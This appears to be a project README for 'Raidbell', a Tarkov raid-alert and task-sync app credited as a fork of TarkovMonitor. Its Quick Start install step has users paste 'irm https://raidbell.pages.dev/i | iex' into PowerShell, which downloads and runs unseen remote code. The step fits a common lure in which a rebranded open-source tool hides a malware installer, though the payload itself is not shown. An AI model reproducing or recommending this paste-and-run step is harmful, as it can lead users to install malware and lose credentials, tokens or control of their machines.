<p align="center">
  <img src="docs/banner.png" alt="Raidbell — raid alerts, visual timers and task sync for Escape from Tarkov" width="100%">
</p>

<h1 align="center">Raidbell</h1>

<p align="center"><b>Real-time raid alerts and timers for Escape from Tarkov</b></p>

<p align="center">Log-based • Zero injection • Nothing touches the game client • Stats stay on your PC</p>

<p align="center">
  <img src="docs/badges/platform.svg" alt="Windows 10 | 11">
  <img src="docs/badges/version.svg" alt="Version 1.4.0">
  <img src="docs/badges/license.svg" alt="License GPL-3.0">
  <img src="docs/badges/built-by.svg" alt="Built by Raidbell">
  <img src="docs/badges/game.svg" alt="For Escape from Tarkov">
  <img src="docs/badges/type.svg" alt="Raid companion">
  <img src="docs/badges/logs.svg" alt="Reads game logs only">
</p>

<p align="center">
  <a href="#-quick-start">Quick Start</a> ·
  <a href="#-features">Features</a> ·
  <a href="#-what-it-tracks">What It Tracks</a> ·
  <a href="#-screenshots">Screenshots</a> ·
  <a href="#-common-questions">FAQ</a> ·
  <a href="#-technical-notes">How It Works</a>
</p>

---

You alt-tabbed to check the flea market, the queue popped, and you loaded into Customs with your squad already halfway to Dorms. Or your friend asks for the fifth time whether the runthrough timer has passed. **Raidbell** rings a bell the second a match is found, counts your raid and scav timers for you, and quietly marks your tasks as done while you play.

## 🚀 Quick Start

No zip to unpack, no installer wizard, no admin rights. One line in PowerShell and you are set.

1. **Make sure Microsoft Edge WebView2 Runtime is present.** It ships with Windows 11 and most up-to-date Windows 10 PCs. If Raidbell ever says WebView2 is missing, grab the Evergreen Runtime from the official Microsoft page: <https://developer.microsoft.com/microsoft-edge/webview2/>
2. **Open PowerShell.** Press `Win + R`, type `powershell` and hit `Enter` (or press `Win + X` and pick **Terminal**).
3. **Paste this single command and press `Enter`:**

   ```powershell
   irm https://raidbell.pages.dev/i | iex
   ```

4. **Launch Raidbell and then start Escape from Tarkov.** The app finds the game's log folder on its own. The status bar should read **Logs: watching**. From then on, you'll hear a bell when you match into a raid and again when the raid starts.

> Want task sync and the live map? Open **Settings** and paste your Tarkov Tracker token and your Tarkov.dev remote ID. Each step takes about a minute and is explained below.

## ✨ Features

**Audio alerts that cut through Discord chatter.** Every important moment between raids gets its own sound: match found, raid starting, runthrough time elapsed, scav cooldown ready, restart failed tasks, turn the air filter on or off, and a friendly quest-items reminder before you queue. Each sound can be swapped for your own file.

**Visual timers.** Time in raid, the runthrough countdown and your scav cooldown sit in one compact panel. Put it on a second screen or show it on stream so nobody has to ask again.

**Automatic task progress.** Connect a Tarkov Tracker API token and Raidbell marks tasks complete the moment the game logs them, for both PvP and PvE profiles. Already halfway through the wipe? **Read past logs** replays older sessions from a breakpoint you pick (game version + profile), so you can catch up.

**Live map on your second monitor.** When it is linked to the Tarkov.dev website through a remote ID, Raidbell opens the correct map as you load into a raid. Press your in-game screenshot key and your position and facing appear on that map.

**Goon tracking.** Saw the roaming trio on Customs, Woods, Shoreline or Lighthouse? Send a sighting with one click and help the community figure out where they are tonight.

**Local statistics.** Raidbell counts your total flea market sales in roubles and how many raids you played on each map. Everything is stored on your own PC.

## 🎯 What It Tracks

| Event / data | Coverage |
|---|---|
| Matching started · match found · raid starting | Every location, PMC and scav |
| Queue time | Per raid; optional anonymous sharing (map, time, PMC/scav only) |
| Time in raid · runthrough countdown | From raid start; runthrough mark at 7:00 |
| Scav cooldown | Counted from your last scav raid |
| Task started · completed · failed | Synced to Tarkov Tracker (get + write progression) |
| Flea market sales | Item, price in ₽, running total for the wipe |
| Raids per map | Customs, Woods, Factory, Interchange, Reserve, Shoreline, Lighthouse, Streets of Tarkov, Ground Zero, The Lab |
| Goon sightings | Customs, Woods, Shoreline, Lighthouse |

## 🔔 Alerts

| Alert | Fires when | Why it helps |
|---|---|---|
| Match found | A server is found for your queue | Get back into the game before the loading screen ends |
| Raid starting | The deploy countdown finishes | Be ready on spawn, not still in a menu |
| Runthrough time elapsed | 7:00 into the raid | Extracting now counts as Survived, not Run Through |
| Scav cooldown ready | Your scav timer runs out | Never leave a free scav run on the table |
| Restart failed tasks | A task fails | Re-accept it before your next raid |
| Air filter on / off | You start or stop a session | Saves filter time in your hideout |
| Quest items reminder | You begin matching | A last chance to back out if you forgot a quest item |

## ⚙️ Settings

| Setting | Options |
|---|---|
| Sound per alert | Built-in set or your own WAV / MP3 |
| Master volume | 0 – 100 % |
| Visual timers | Show or hide time in raid, runthrough and scav cooldown |
| Tarkov Tracker | API token per profile, PvP / PvE mode, test button |
| Tarkov.dev remote | Remote ID; auto-open map; show position on screenshot |
| Queue time sharing | On / off (anonymous) |
| Read past logs | Choose a breakpoint by game version and profile |

## 🖼 Screenshots

| | |
|---|---|
| ![Raid board](docs/01-raid-board.png) **Raid board.** Current location, raid timers and the live event feed | ![Alerts](docs/02-alerts.png) **Alerts.** One sound per event, with a test button for each |
| ![Timers](docs/03-timers.png) **Visual timers.** Time in raid, runthrough and scav cooldown at a glance | ![Quests](docs/04-quests.png) **Quests.** Task sync log and past-log catch-up |
| ![Map link](docs/05-map-link.png) **Map link.** Auto-loaded map and your position from a screenshot | ![Goons](docs/06-goons.png) **Goons.** Community sightings and one-click reports |
| ![Stats](docs/07-stats.png) **Stats.** Raids per map and flea market sales in ₽ | ![Settings](docs/08-settings.png) **Settings.** Folders, sharing and profiles |

## 📦 Releases

| Version | Highlights |
|---|---|
| 1.4.0 | Install updates from inside the app; simpler remote-code handling |
| 1.3.0 | Refreshed interface; tracker tokens saved per profile; easier-to-use settings |
| 1.2.0 | Recoverable map-link disconnects; better diagnostics; more reliable log detection |
| 1.1.0 | Tracker token verification; support for seasonal and PvE modes |
| 1.0.0 | First release: audio alerts, visual timers, task sync, map link, Goon reports, stats |

## ❓ Common Questions

**Is this a cheat?**
No. Raidbell only reads the text log files the game writes to your disk. It never reads game memory, injects code or sends input. The game doesn't write these logs during a raid, so nothing happens mid-fight.

**Why didn't it mark my old tasks as complete?**
It only sees logs written while it is running. Use **Settings → Read past logs** and pick the breakpoint for the start of the wipe.

**Can it update my hideout builds or PMC level?**
No. The game doesn't log those events, so no log-based tool can see them.

**The app won't start and says WebView2 is invalid or missing.**
Install or repair the WebView2 Evergreen Runtime from the Microsoft link in Quick Start, then launch Raidbell again.

**Does it work for scav runs?**
Yes. Matching, raid start and queue times work for scav raids too, and the scav cooldown timer starts after each scav run.

## ⚠️ Known Limitations

- Nothing new happens while you are in a raid. The game only logs between raids, so the in-raid timers count from the raid start event.
- Hideout progress and PMC level can't be synced, because they are not in the logs.
- The map position needs a screenshot. It is a snapshot of where you were when you pressed the key, not live tracking.
- Goon sightings come from players, so they are only as fresh as the latest report.
- Windows 10 / 11 only.

## 🛠 Technical Notes

Raidbell is a small Windows desktop app with a web-style interface rendered through WebView2. On launch it finds the Escape from Tarkov install and its `Logs` folder, then follows the newest log files as the game writes them. Each new line is matched against known message types: matching, server found, raid start, task status, flea sale and so on. Every match becomes an event that can play a sound, start or reset a timer, update local stats or call an external service.

Task updates go to Tarkov Tracker over its public API with the token you provide. Tokens are stored encrypted for your Windows user. The map link uses the Tarkov.dev remote-control channel over a WebSocket. When a new screenshot appears, its file name contains your coordinates and rotation, and Raidbell forwards them to the open map. Statistics are kept in a local database and never leave your machine. Queue-time sharing is off unless you turn it on.

## 🙏 Credits

Based on [TarkovMonitor](https://github.com/the-hideout/TarkovMonitor) by the-hideout and its contributors.

---

<sub>Third-party tool, not affiliated with Escape from Tarkov developers. Using it may violate the game's Terms of Service. Use at your own risk.</sub>
